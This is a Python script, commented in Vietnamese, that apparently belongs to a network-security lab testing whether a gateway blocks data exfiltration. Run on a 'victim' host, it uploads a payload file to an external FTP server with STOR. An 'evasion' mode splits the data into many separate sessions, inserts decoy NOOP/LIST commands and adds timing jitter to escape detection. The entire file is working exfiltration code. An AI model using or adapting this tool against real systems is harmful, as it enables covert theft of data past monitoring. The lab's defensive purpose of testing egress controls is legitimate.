#!/usr/bin/env python3
"""Kenh 3 - FTP Upload exfiltration (chay tren Victim).

Lam dung dung chuc nang (overt misuse): dang nhap FTP server cua ben nhan roi
tai nguyen file bang lenh STOR qua kenh du lieu Passive.

  baseline : mot phien Passive, nguyen file bang STOR.
  evasion  : chia file nhieu phan, moi phan mot phien rieng, xen LIST/NOOP vo hai.

Ket noi TRUC TIEP toi External:EXT_IP:21. O che do block cua Gateway, iptables
egress chan ngay o buoc bat tay TCP (External ngoai whitelist IP) -> ket noi that bai.
Dung ftplib trong thu vien chuan.
"""
import argparse
import ftplib
import hashlib
import io
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "common"))
from exfil_lib import read_payload, chunks, jitter, new_session, load_env  # noqa: E402


def stor(host, port, user, passwd, remote_name, blob, timeout=8):
    """Mot phien FTP Passive: dang nhap -> STOR -> QUIT."""
    ftp = ftplib.FTP()
    ftp.connect(host, int(port), timeout=timeout)
    ftp.login(user, passwd)
    ftp.set_pasv(True)
    try:
        ftp.cwd("upload")
    except ftplib.error_perm:
        pass  # thu muc upload co the la home mac dinh
    ftp.storbinary(f"STOR {remote_name}", io.BytesIO(blob))
    return ftp  # tra ve de con xen LIST/NOOP o bien the evasion


def main():
    env = load_env()
    ap = argparse.ArgumentParser()
    ap.add_argument("variant", choices=["baseline", "evasion"])
    ap.add_argument("--host", default=env.get("EXT_IP", "10.10.20.10"))
    ap.add_argument("--port", default=env.get("FTP_PORT", "21"))
    ap.add_argument("--user", default=env.get("FTP_LAB_USER", "labftp"))
    ap.add_argument("--passwd", default=env.get("LAB_ONLY_FTP_PASSWORD", "ftp_lab_only"))
    args = ap.parse_args()

    data = read_payload()
    session = new_session("ftp")
    full_hash = hashlib.sha256(data).hexdigest()
    # baseline: nguyen file; evasion: nhieu phan nho, moi phan mot phien.
    size = len(data) if args.variant == "baseline" else 128 * 1024
    parts = list(chunks(data, size))

    sent = 0
    for seq, part in enumerate(parts):
        remote = f"{session}.bin" if args.variant == "baseline" else f"{session}.part{seq:03d}"
        try:
            ftp = stor(args.host, args.port, args.user, args.passwd, remote, part)
            if args.variant == "evasion":
                try:
                    ftp.voidcmd("NOOP")
                    ftp.nlst()  # LIST vo hai de pha nhip
                except ftplib.all_errors:
                    pass
            ftp.quit()
        except ftplib.all_errors as exc:
            print(f"[ftp] seq={seq} that bai: {exc} "
                  f"(che do block: iptables chan o bat tay TCP vi External ngoai whitelist)")
            break
        except OSError as exc:
            print(f"[ftp] seq={seq} khong ket noi duoc: {exc}")
            break
        sent += len(part)
        print(f"[ftp] STOR {remote} bytes={len(part)} (phien {seq+1}/{len(parts)})")
        jitter(args.variant)

    print(f"[ftp] session={session} variant={args.variant} da gui {sent}/{len(data)} bytes; "
          f"sha256(goc)={full_hash}")
    print(f"[ftp] So khop o External:  sha256sum /home/{args.user}/upload/{session}*")


if __name__ == "__main__":
    main()
